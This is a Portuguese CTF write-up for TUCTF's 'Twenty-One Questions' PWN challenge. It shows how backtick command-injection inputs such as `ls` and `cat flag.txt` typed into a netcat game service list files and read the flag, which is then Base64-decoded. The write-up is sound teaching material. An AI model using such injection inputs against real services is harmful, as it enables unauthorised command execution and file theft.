# WriteUp: Twenty-One Questions

## Descrição do Desafio:
**Autor**: [Adam Frye](https://www.linkedin.com/in/adammfrye/) \
**Categoria**: PWN \
**Dificuldade**: Fácil \
**Descrição**:
> A hacking group has infected our servers with ransomware that encrypted all of our important files. However, there appears to be a game of 21 questions attached that we believe can be used to find the key to unencrypt our servers. Can you find the flag that we need?

## Solução
O desafio não oferece nenhum arquivo, tudo o que temos disponível é um IP e uma porta. Utilizando o NetCat neles temos acesso à seguinte interface:

{% code title="analise" overflow="wrap" lineNumbers="true" %}

```bash
-> nc chal.tuctf.com 30007
Join me for a game of 21 Questions. Can you guess what I'm thinking of? Ask away!
Question 1/21 > yes
The answer to "yes" is No.
Question 2/21 > no
The answer to "no" is Yes.
Question 3/21 > yes
The answer to "yes" is Yes.
Question 4/21 > yes
The answer to "yes" is Yes.
Question 5/21 > yes
The answer to "yes" is Yes.
Question 6/21 > no
The answer to "no" is Yes.
Question 7/21 > t
The answer to "t" is Yes.
Question 8/21 > 0
The answer to "0" is No.
Question 9/21 > $
The answer to "$" is No.
Question 10/21 > #
The answer to "" is No.
Question 11/21 > `
The answer to "" is No.
Question 12/21 > ;
The answer to "" is No.
Question 13/21 > \\
The answer to "\" is No.
Question 14/21 > /
The answer to "/" is No.
Question 15/21 > 0
The answer to "0" is No.
Question 16/21 > 90
The answer to "90" is Yes.
Question 17/21 > \0
The answer to "0" is Yes.
Question 18/21 > ``
The answer to "" is Yes.
Question 19/21 > `hello`
The answer to "" is No.
Question 20/21 > ls
The answer to "ls" is Yes.
Question 21/21 Make your final guess! > hawk
The answer to "hawk" is No.
Out of questions. See you next time!
```

{% endcode %}

Visualmente é um simples aplicativo em que digitamos alguma coisa e recebemos uma resposta para isso. Olhando por cima é possível notar que não há nenhum padrão óbvio entre as respostas, e executando mais algumas vezes isso fica claro, respostas que eram "Yes" se tornam "No". Então a solução do desafio provavelmente não está relacionada a resolver essas respostas, e sim em alguma falha, afinal, estamos em um desafio da categoria PWN.

O curioso é que no exemplo anterior, tem algumas entradas cuja a resposta do aplicativo é vazia, são eles: ";", "#", "`" e "\". Isso possivelmente indica uma falha no tratamento da entrada, e que provavelmente é possível injetar comandos. E de fato é isso, após alguns testes foi possível obter o seguinte resultado:

{% code title="solve" overflow="wrap" lineNumbers="true" %}

```bash
-> nc chal.tuctf.com 30007
Join me for a game of 21 Questions. Can you guess what I'm thinking of? Ask away!
Question 1/21 > `` `ls` ``
The answer to "app.py flag.txt" is Yes.
Question 2/21 > `` `cat flag.txt` ``
The answer to "VFVDVEZ7WWlrM3MhX1kwdV9GMHVuZF9tMyF9" is No.
```

{% endcode %}

De fato era uma injeção de comandos, e com isso obtemos a flag: `VFVDVEZ7WWlrM3MhX1kwdV9GMHVuZF9tMyF9`. Porém, ela está em Base64, então após retirar ela da base obtemos: `TUCTF{Yik3s!_Y0u_F0und_m3!}`

## Autor da WriteUp
[Membro de Exploitation - HenriUz](https://github.com/HenriUz)